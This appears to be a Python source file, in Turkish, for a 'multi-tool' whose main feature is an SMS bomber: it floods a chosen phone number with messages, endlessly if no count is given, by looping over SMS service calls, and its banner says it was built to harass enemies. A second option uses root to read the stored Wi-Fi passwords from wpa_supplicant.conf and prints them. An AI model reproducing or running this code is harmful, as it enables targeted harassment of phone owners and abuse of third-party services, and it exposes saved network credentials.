from colorama import Fore, Style
from time import sleep
from os import system
from sms_api import SendSms
import subprocess
import socket   # ← IP için eklendi

# --- Başlangıç Bilgilendirme Ekranı (Saniye Kaldırıldı) ---
system("cls||clear")
print(Fore.LIGHTGREEN_EX + """                   
**************************************************
* MURAT MULTI-TOOL v2.5 - 2026              *
* SMS BOMBER & WIFI PASS RECOVERY           *
* Bu program eglence ve hasimleri sikmek icin olusturuldu.      *
**************************************************
""" + Style.RESET_ALL)
sleep(1)

# sms_api.py içindeki tüm servis fonksiyonlarını otomatik çekiyoruz
servisler_sms = []
for attribute in dir(SendSms):
    attribute_value = getattr(SendSms, attribute)
    if callable(attribute_value) and not attribute.startswith('__'):
        servisler_sms.append(attribute)

def wifi_sifre_bul():
    system("cls||clear")
    print(Fore.LIGHTCYAN_EX + "--- Kayıtlı Wi-Fi Şifreleri (Root Gerekir) ---\n" + Style.RESET_ALL)
    try:
        komut = "su -c 'cat /data/misc/wifi/wpa_supplicant.conf | grep -E \"ssid=|psk=\"'"
        cikti = subprocess.check_output(komut, shell=True).decode('utf-8')
        if cikti:
            temiz_cikti = cikti.replace('"', '').replace('ssid=', 'Ağ Adı: ').replace('psk=', 'Şifre: ')
            print(Fore.LIGHTWHITE_EX + temiz_cikti)
        else:
            print(Fore.LIGHTRED_EX + "Kayıtlı ağ bulunamadı.")
    except:
        print(Fore.LIGHTRED_EX + "Hata: Root izni reddedildi veya cihaz uyumsuz.")
    
    print(Fore.LIGHTYELLOW_EX + "\nAna menüye dönmek için 'Enter' tuşuna bas...")
    input()

def cihaz_ip_goster():
    system("cls||clear")
    print(Fore.LIGHTCYAN_EX + "--- Cihaz IP Adresi ---\n" + Style.RESET_ALL)
    
    try:
        # En yaygın kullanılan yerel IP'yi almaya çalışıyoruz
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))  # Google DNS'e bağlanarak kendi IP'mizi öğreniyoruz
        ip = s.getsockname()[0]
        s.close()
        print(Fore.LIGHTGREEN_EX + f"→ Yerel IP: {ip}" + Style.RESET_ALL)
    except Exception:
        # Alternatif basit yöntem (çoğu zaman 127.0.0.1 verir ama deniyoruz)
        try:
            ip = socket.gethostbyname(socket.gethostname())
            print(Fore.LIGHTGREEN_EX + f"→ Yerel IP: {ip}" + Style.RESET_ALL)
        except:
            print(Fore.LIGHTRED_EX + "IP alınamadı. (Wi-Fi bağlı mı?)")
    
    print(Fore.LIGHTYELLOW_EX + "\nAna menüye dönmek için 'Enter' tuşuna bas...")
    input()

while 1:
    system("cls||clear")
    print(Fore.LIGHTGREEN_EX + r"""
     _                                ____  __  __ ____    ____   ___ ____   __   
  MURAT MULTI-TOOL (2026)
""" + Style.RESET_ALL)
    
    print(
        f"{Fore.LIGHTGREEN_EX}olanlardan ben sorumlu degilim!!!.{Style.RESET_ALL}    "
        f"{Fore.LIGHTBLUE_EX}Geliştirici: {Style.RESET_ALL}MURAT_TT    "
        f"{Fore.LIGHTRED_EX}Servis Sayısı:{Style.RESET_ALL} {len(servisler_sms)}"
    )
    print()  
    
    try:
        print(Fore.LIGHTWHITE_EX + 
              " 1- SMS Gönder (Bomber)\n"
              " 2- Wi-Fi Şifrelerini Göster (Root)\n"
              " 3- Cihaz IP'sini Göster\n"          # ← yeni satır
              " 4- Çıkış")
        secim = input(Fore.LIGHTGREEN_EX + "\n Seçim: ")
        if secim == "": continue
        secim = int(secim)
    except ValueError:
        print(Fore.LIGHTRED_EX + "Hatalı giriş!")
        sleep(1)
        continue

    if secim == 1:
        system("cls||clear")
        print(Fore.LIGHTWHITE_EX + "Numarayı yazın (Başında '0' olmadan, 10 hane): "+ Fore.LIGHTGREEN_EX, end="")
        tel_no = input()
        
        print(Fore.LIGHTWHITE_EX + "numara onaylamak için Enter: "+ Fore.LIGHTGREEN_EX, end="")
        mail = input()
        
        try:
            print(Fore.LIGHTWHITE_EX + "Kaç adet SMS? (Sonsuz için Enter): "+ Fore.LIGHTGREEN_EX, end="")
            adet_girdi = input()
            kere = int(adet_girdi) if adet_girdi else None
            
            print(Fore.LIGHTWHITE_EX + "Saniye aralığı (Örn: 1): "+ Fore.LIGHTGREEN_EX, end="")
            aralik = int(input())
        except ValueError:
            print(Fore.LIGHTRED_EX + "Hatalı değer!")
            sleep(1)
            continue

        system("cls||clear")
        print(Fore.LIGHTYELLOW_EX + f"Saldırı Başlatıldı: {tel_no}\n" + Style.RESET_ALL)
        
        sms_obj = SendSms(tel_no, mail)
        
        if kere is None:
            while True:
                for servis in servisler_sms:
                    print(Fore.LIGHTBLUE_EX + f"[+] Gönderiliyor: {servis}")
                    exec(f"sms_obj.{servis}()")
                    sleep(aralik)
        else:
            while sms_obj.adet < kere:
                for servis in servisler_sms:
                    if sms_obj.adet >= kere: break
                    print(Fore.LIGHTBLUE_EX + f"[{sms_obj.adet + 1}] İşlem: {servis}")
                    exec(f"sms_obj.{servis}()")
                    sleep(aralik)
            
            print(Fore.LIGHTGREEN_EX + "\nTamamlandı. Ana menü için 'Enter' bas.")
            input()

    elif secim == 2:
        wifi_sifre_bul()

    elif secim == 3:           # ← yeni seçenek
        cihaz_ip_goster()

    elif secim == 4:           # eskiden 3'tü, şimdi 4 oldu
        print(Fore.LIGHTRED_EX + "Çıkış yapılıyor...")
        break

    else:
        print(Fore.LIGHTRED_EX + "Geçersiz seçim!")
        sleep(1)